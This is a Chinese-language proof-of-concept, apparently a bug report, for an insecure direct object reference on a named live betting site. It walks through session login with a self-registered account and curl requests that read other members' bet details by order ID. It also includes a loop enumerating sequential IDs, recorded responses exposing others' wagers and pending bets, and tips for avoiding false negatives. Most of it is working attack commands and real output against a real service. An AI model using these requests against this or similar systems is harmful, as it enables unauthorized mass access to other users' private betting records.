# ============================================================
# s198.pw /lotto/lgw/orders//detail/{orderDetailId} 越权读他人注单
# 性质：读族只做会话认证、不做订单归属校验（IDOR）
# 影响：任意自建会员 token + 连续数字 ID ⇒ 全站任意注单明细可读，含未开奖在途单
# ============================================================

## 0. 前置
#  - 一枚可登录的普通会员账号（本站注册链可用 geetest v3 回落自助建号，无需真实短信）
#  - 该账号从未下注（用于排除「这些单是我的」）
#  - 执行机：bash + curl，必须 --noproxy '*' -4 --path-as-is
#    （保双斜杠是路由前提；不绕代理会被改写造成假阴性；强制 IPv4 避开 CF 的 v6 不稳定面）
H=https://www.s198.pw
MER='Merchant: s198hkdf1'        # 前端 bundle 硬编码的租户码，是路由前提，不是凭据
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

## 1. 取会话（DES 信封 + RSA 加密的 DES key）
#  1.1 现取当轮 RSA 模数（零凭据）
curl -sS --noproxy '*' -4 -m 25 -A "$UA" \
  "$H/wps/session/key/rsa?t=$(date +%s%3N)" \
  -H "$MER" -H 'Device: web' -H 'Language: zh-CN'
#  1.2 本地生成 DES key，用 RSA 公钥加密后放 Encryption 头；
#      body {"value":"<DES(username|password|geetestChallenge|geetestSeccode)>"}
curl -sS --noproxy '*' -4 -m 30 -A "$UA" -X POST "$H/wps/session/login" \
  -H "$MER" -H 'Device: web' -H 'Language: zh-CN' -H 'Content-Type: application/json' \
  -H "Encryption: <RSA(DESKEY)>" --data-binary '{"value":"<DES(...)>"}'
#  期望：200 {"success":true,"value":{"token":"<36位UUID>",...}}
#  注意：token 直接放 Authorization，不加 Bearer；也不需要 POST /lgw/sessions 桥接
TOK='<36位UUID>'

## 2. 请求模板
C=(--noproxy '*' -4 -k --path-as-is -m 30 -A "$UA"
   -H "$MER" -H 'Device: web' -H 'Language: zh-CN'
   -H "Authorization: $TOK" -H 'X-Gateway-Version: 1' -H 'Accept: */*'
   -H "Origin: $H" -H "Referer: $H/")

## 3. 本人基线（必做）
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$H/lotto/lgw/orders//today?gameId=-1&page=1&size=10"
#   实测：HTTP/2 200 / 33B / {"orders":null,"orderSumTO":null}
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$H/lotto/lgw/orders//today/content?gameId=-1&size=10"
#   实测：HTTP/2 200 / 2B / []
#   ⇒ 本号订单面为空，「后续读到的单不可能属于会话持有人」

## 4. 主判据：同一 token 直取他人 orderDetailId
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$H/lotto/lgw/orders//detail/1762732363"
#   实测：HTTP/2 200 / 480B
#   {"orderDetailId":1762732363,"orderMasterId":1644117560,"gameCode":"JISU28",
#    "gameGroupCode":"PCB","numero":"74476695","orderNumber":"T874476695DZBQ3AF",
#    "chasingOrder":1,"stakes":1,"orderStatus":4,"multiple":1,
#    "bettingSumAmount":3,"winningAmount":46.35,"winningNumber":"5,4,9",
#    "bettingTime":1794234831591,...,"odds":15.45,...}

#   追加：逐注内容面
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$H/lotto/lgw/orders//detail/1762732363/info?page=1&size=10"
#   实测：200 / 375B
#   {"content":[{"playId":1907,"playCode":"SpecialSum_PCB","stakes":1,
#    "bettingAmount":3,"bettingContent":"18,,,,","singleBettingPrice":3,
#    "winAmount":46.35,...}],"totalElements":1,...}
#   另可按 orderMasterId 走等价面：/lotto/lgw/orders//info/{orderMasterId}?page=1&size=10

## 5. 阴性对照（必做）
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$H/lotto/lgw/orders//detail/999999999"
#   实测：HTTP/2 404 / content-length: 0（空体）
curl -sS "${C[@]}" -w '\n%{http_code} %{size_download}\n' \
  "$H/lotto/lgw/orders//detail?orderNo=<他人单号>&numero=<期号>"
#   实测：HTTP/2 404 / 0B
#   ⇒ 200/480B 与 404/0B 形成存在性分叉，排除「任意 ID 都 200 的统一伪造响应」；
#   ⇒ 同时订正：本部署只挂 path 参数形态，WADL 声明的 query 形态未生效

## 6. 顺序 ID 可枚举（3~4 档自证连续性）
for id in 1762732364 1762732365 1762732366 1762800000; do
  curl -sS "${C[@]}" -w "\n[$id] %{http_code} %{size_download}\n" \
    "$H/lotto/lgw/orders//detail/$id"
  sleep 4.6
done
#   实测（每单号只打 1 档）：
#    1762732364 → 200 / 479B / orderNumber=T874476695DZBQ3KF / orderStatus=5
#    1762732365 → 200 / 489B / orderNumber=CQ11091354DZBSQOZ / gameCode=HNFFC
#    1762732366 → 200 / 495B / orderNumber=K511014032DZBSHBA / gameCode=TCG11X5
#    1762800000 → 200 / 468B / orderNumber=TL02611101GBGIOSZ / gameCode=TL3DG
#                  orderStatus=2（未开奖在途单），winningNumber=null、winningAmount=null
#   ⇒ 4/4 命中，orderDetailId 连号 +1~+2，可顺序遍历全站注单

## 7. 判据汇总
# 成立（三条同时）：
#   ① 本人 orders//today 为 null、today/content 为 []（排除自有订单）
#   ② 同一 token 打他人真实 detail 返回 200 且字段全开
#      （orderNumber / bettingSumAmount / winningAmount / odds / bettingTime）
#   ③ 不存在 ID 回 404/0B；邻近连号连续命中
# 证伪：
#   - 他人真实 ID 返回 401/403/404（像 999999999 那样）
#   - 响应体被裁剪到不含金额/单号字段
#   - 本人 today 实际非空（说明这些单可能属本人）

## 8. 常见失败原因（按踩坑频率排序）
#  1) curl 不加 --path-as-is → // 被规范化成 / ⇒ 404（最常见假阴性）
#  2) Authorization 加了 Bearer 前缀，或忘记先走 /wps/session/login 换 token
#     → x-error-code: login.not.session
#  3) 漏 Merchant 头 → 租户路由不出去
#  4) 走本机 HTTP 代理 / 只用 IPv6 → 响应被改写或超时；必须 --noproxy '*' -4
#  5) 拿 WADL 里的 query 形态 //detail?orderNo= 当入口 → 本部署未挂载，恒 404
#  6) 会话过期需重登；这是会话问题，不是漏洞不成立

## 9. 影响与边界
# 已证：任意会员会话（可自助注册）+ 顺序数字 ID = 读全站任意注单明细；
#       无需订单归属凭据、无需他人 token、无需 /lgw/sessions 桥接。
# 泄露字段：orderDetailId / orderMasterId / orderNumber / gameCode / gameGroupCode /
#           numero / stakes / multiple / bettingSumAmount / winningAmount / winningNumber /
#           bettingTime / odds / pkMode 参数；经 /info 面另泄露 playCode / bettingContent。
# 不含 customerId / customerName / mobile 等直接身份字段（故未定 critical），
# 但 orderNumber + bettingTime + 投注内容足以定位单一个体行为，且覆盖未开奖在途单。
# 与零凭据 winning/recent 面（只给最新中奖 top 若干、且已结算）互补：本条按 ID 直取、
# 可全量枚举、含在途单，暴露面更大。
# 与 /lgw/internal/orders/cancel（撤单 IDOR）衔接：撤单需要 (customerId, orderDetailId) 配对，
# 而本条 detail 响应体不含 customerId，故该配对仍需从别处补齐，不能单靠本条闭合撤单链。